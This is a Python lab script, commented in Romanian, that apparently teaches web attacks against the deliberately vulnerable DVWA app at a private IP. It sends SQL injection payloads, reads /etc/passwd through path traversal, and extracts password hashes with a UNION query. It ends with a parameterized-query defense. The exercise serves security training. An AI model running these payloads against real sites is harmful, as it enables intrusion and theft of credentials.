import re
import sqlite3
from arsenal.web.client import cere

# Inlocuieste PHPSESSID cu valoarea sesiunii tale active din browser (DVWA Security: low)
COOKIES = {"PHPSESSID": "a7f39c1b84e20d56f91c3a8b42", "security": "low"}
TINTA = "http://192.168.56.101/dvwa"


def main():
    url = f"{TINTA}/vulnerabilities/sqli/"

    # B1. Cererea normala, ca reper
    normal = cere(url, params={"id": "1", "Submit": "Submit"}, cookies=COOKIES)
    print(len(normal.text), "octeti")

    # B2. Payload-ul care sparge comanda
    payload = "1' OR '1'='1"
    atac = cere(url, params={"id": payload, "Submit": "Submit"}, cookies=COOKIES)
    if len(atac.text) > len(normal.text):
        print("posibil SQLi")

    # B3. Automatizare peste o lista de payloaduri
    payloads = ["1' OR '1'='1", "1' OR 1=1-- -", "1' AND '1'='2"]
    for pl in payloads:
        r = cere(url, params={"id": pl, "Submit": "Submit"}, cookies=COOKIES)
        flag = " [MAI LUNG]" if len(r.text) > len(normal.text) else ""
        print(pl, "->", len(r.text), flag)

    # B4. Path traversal / LFI
    url2 = f"{TINTA}/vulnerabilities/fi/"
    p = "../../../../etc/passwd"
    r_lfi = cere(url2, params={"page": p}, cookies=COOKIES)
    if "root:" in r_lfi.text:
        print("LFI confirmat:")
        for linie in r_lfi.text.splitlines()[:5]:
            print(" ", linie)

    # B5. Extragere cu UNION si regex
    pl_union = "1' UNION SELECT user, password FROM users -- -"
    r_union = cere(url, params={"id": pl_union, "Submit": "Submit"}, cookies=COOKIES)
    perechi = re.findall(r"([a-f0-9]{32})", r_union.text)
    print("Hash-uri extrase:", perechi)

    # B6. Apararea: interogare parametrizata locala
    db = sqlite3.connect(":memory:")
    db.execute("CREATE TABLE u(nume, parola)")
    db.execute("INSERT INTO u VALUES ('ana', 'x')")
    rau = "' OR '1'='1"
    q = "SELECT * FROM u WHERE nume = ?"
    print("Aparare (rezultat parametrizat):", db.execute(q, (rau,)).fetchall())


if __name__ == "__main__":
    main()
